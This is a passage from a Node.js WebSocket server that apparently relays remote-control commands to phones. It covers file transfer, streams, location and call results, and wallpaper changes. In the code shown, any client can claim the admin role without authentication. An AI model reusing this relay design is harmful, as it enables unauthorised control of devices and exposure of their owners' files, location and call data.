        try { json(res, 504, { err: 'upload timeout' }); } catch (_) {}
      }, 30000);
    };
    arm();

    try {
      d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_put', tid, path: dir, name }));
    } catch (_) {
      transfers.delete(tid);
      clearTimeout(t.timer);
      return json(res, 410, { err: 'gone' });
    }

    streamUp(d, tid, req, arm, ok => {
      clearTimeout(t.timer);
      if (!ok) {
        const x = transfers.get(tid);
        if (x) {
          transfers.delete(tid);
          try { json(res, 410, { err: 'gone' }); } catch (_) {}
        }
        return;
      }
      if (alive(d.ws)) {
        try {
          d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_put_end', tid }));
        } catch (_) {
          const x = transfers.get(tid);
          if (x) { transfers.delete(tid); try { json(res, 410, { err: 'gone' }); } catch (_) {} }
        }
      }
    });
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('404');
});

/* ==================== WEBSOCKET ==================== */

const wss = new WebSocketServer({
  server,
  path: '/ws',
  maxPayload: 32 * 1024 * 1024,
  perMessageDeflate: false,
  clientTracking: true
});

wss.on('connection', ws => {
  ws.role = null;
  ws.sub = null;
  ws.alive = true;
  ws.on('pong', () => { ws.alive = true; });

  ws.on('message', (data, isBinary) => {
    if (isBinary) return onBinary(ws, data);

    let m;
    try { m = JSON.parse(data.toString()); } catch (_) { return; }

    if (m.type === 'hello') return onHello(ws, m);
    if (m.type === 'ping') { if (alive(ws)) ws.send('{"type":"pong"}'); return; }
    if (m.type === 'sub') { ws.sub = m.id; return; }
    if (m.type === 'cmd') return onCmd(ws, m);
    if (m.type === 'res' || m.type === 'loc' || m.type === 'call') return onRes(ws, m);
    if (m.type === 'file_meta' || m.type === 'file_err' ||
        m.type === 'file_end' || m.type === 'file_put_done') return onFile(m);
  });

  ws.on('close', () => {
    admins.delete(ws);
    stopOrphanStreams(ws);

    if (ws.role !== 'device' || !ws.deviceId) return;

    const d = devices.get(ws.deviceId);
    const wasThis = d && d.ws === ws;
    if (wasThis) {
      d.online = false;
      d.ws = null;
      d.lastSeen = Date.now();
      pushDevices();
      pushStatus(d.id, false);
    }

    for (const [tid, t] of transfers) {
      if (t.deviceId !== ws.deviceId) continue;
      if (t.kind === 'dl') {
        if (t.started) {
          try { t.res.end(); } catch (_) {}
        } else {
          try { json(t.res, 504, { err: 'device gone' }); } catch (_) {}
        }
      } else {
        try { json(t.res, 410, { err: 'gone' }); } catch (_) {}
      }
      clearTimeout(t.timer);
      transfers.delete(tid);
    }
  });

  ws.on('error', () => {});
});

function onHello(ws, m) {
  if (m.role === 'device') {
    const id = String(m.id || '').slice(0, 64) || crypto.randomBytes(8).toString('hex');
    const old = devices.get(id);
    if (old && old.ws && old.ws !== ws) { try { old.ws.close(); } catch (_) {} }

    ws.role = 'device';
    ws.deviceId = id;
    devices.set(id, { id, info: m.info || {}, ws, online: true, lastSeen: Date.now() });
    if (alive(ws)) ws.send(JSON.stringify({ type: 'welcome', id }));
    pushDevices();
    pushStatus(id, true);
    return;
  }

  if (m.role === 'admin') {
    ws.role = 'admin';
    admins.add(ws);
    if (alive(ws)) ws.send(JSON.stringify({ type: 'devices', list: deviceList() }));
  }
}

function onCmd(ws, m) {
  if (ws.role !== 'admin') return;
  const d = devices.get(m.device);
  if (!d || !d.online || !alive(d.ws)) {
    if (alive(ws)) ws.send(JSON.stringify({ type: 'res', id: m.id, ok: false, err: 'offline' }));
    return;
  }
  ws.sub = m.device;
  if (START_KIND[m.cmd]) addStream(ws, m.device, START_KIND[m.cmd]);
  if (STOP_KIND[m.cmd]) delStream(ws, m.device, STOP_KIND[m.cmd]);
  d.ws.send(JSON.stringify({ type: 'cmd', id: m.id, cmd: m.cmd, ...(m.args || {}) }));
}

function onRes(ws, m) {
  if (ws.role !== 'device') return;
  const s = JSON.stringify(m);
  for (const a of admins) if (a.sub === ws.deviceId && alive(a)) a.send(s);
}

function onBinary(ws, data) {
  if (ws.role === 'device') {
    if (data.length < 5) return;
    const type = String.fromCharCode(data[0]);
    const tid = data.readUInt32BE(1);
    if (type === 'F') {
      const t = transfers.get(tid);
      if (t && t.kind === 'dl') {
        try { t.res.write(data.subarray(5)); } catch (_) {}
      }
      return;
    }
    for (const a of admins) if (a.sub === ws.deviceId && alive(a)) a.send(data);
    return;
  }
  if (ws.role === 'admin') {
    const d = devices.get(ws.sub);
    if (d && alive(d.ws)) d.ws.send(data);
  }
}

function onFile(m) {
  const t = transfers.get(m.tid);
  if (!t) return;

  if (m.type === 'file_meta') {
    if (t.started || t.res.writableEnded) { transfers.delete(m.tid); return; }
    t.started = true;
    clearTimeout(t.timer);

    const total = Number(m.size || 0);
    const start = Number(m.start || 0);
    const len = Number(m.len || 0);

    let code = 200;
    let from = 0;
    let to = total - 1;

    if (t.rng) {
      from = Math.min(start, Math.max(0, total - 1));
      to = len > 0 ? Math.min(total - 1, from + len - 1) : total - 1;
      code = 206;
    }

    const headers = {
      'Content-Type': t.mime,
      'Cache-Control': 'no-store',
      'Accept-Ranges': 'bytes',
      'Content-Disposition': (t.inline ? 'inline' : 'attachment') + '; filename="' + t.name + '"'
    };
    if (code === 206) {
      headers['Content-Range'] = 'bytes ' + from + '-' + to + '/' + total;
      headers['Content-Length'] = String(Math.max(0, to - from + 1));
    } else if (total > 0) {
      headers['Content-Length'] = String(total);
    }

    try { t.res.writeHead(code, headers); } catch (_) {}
    return;
  }

  if (m.type === 'file_err') {
    clearTimeout(t.timer);
    transfers.delete(m.tid);
    try {
      if (t.started) t.res.end();
      else { t.res.statusCode = 404; t.res.end('not found'); }
    } catch (_) {}
    return;
  }

  if (m.type === 'file_end') {
    transfers.delete(m.tid);
    try { t.res.end(); } catch (_) {}
    return;
  }

  if (m.type === 'file_put_done') {
    transfers.delete(m.tid);
    if (t.kind === 'wall' && m.ok && m.path) {
      const d = devices.get(t.deviceId);
      if (d && alive(d.ws)) {
        d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'wallpaper_set', path: m.path }));
      }
      try { json(t.res, 200, { ok: true }); } catch (_) {}
      return;
    }
    try { json(t.res, 200, { ok: !!m.ok }); } catch (_) {}
  }
}

setInterval(() => {
  const now = Date.now();
  for (const [id, d] of devices) {
    if (!d.online && now - d.lastSeen > OFFLINE_TTL) devices.delete(id);
  }
  for (const ws of wss.clients) {
    if (ws.alive === false) { try { ws.terminate(); } catch (_) {} continue; }
    ws.alive = false;
    try { ws.ping(); } catch (_) {}
  }
}, 30000);

server.listen(PORT, () => console.log('phcpw on ' + PORT));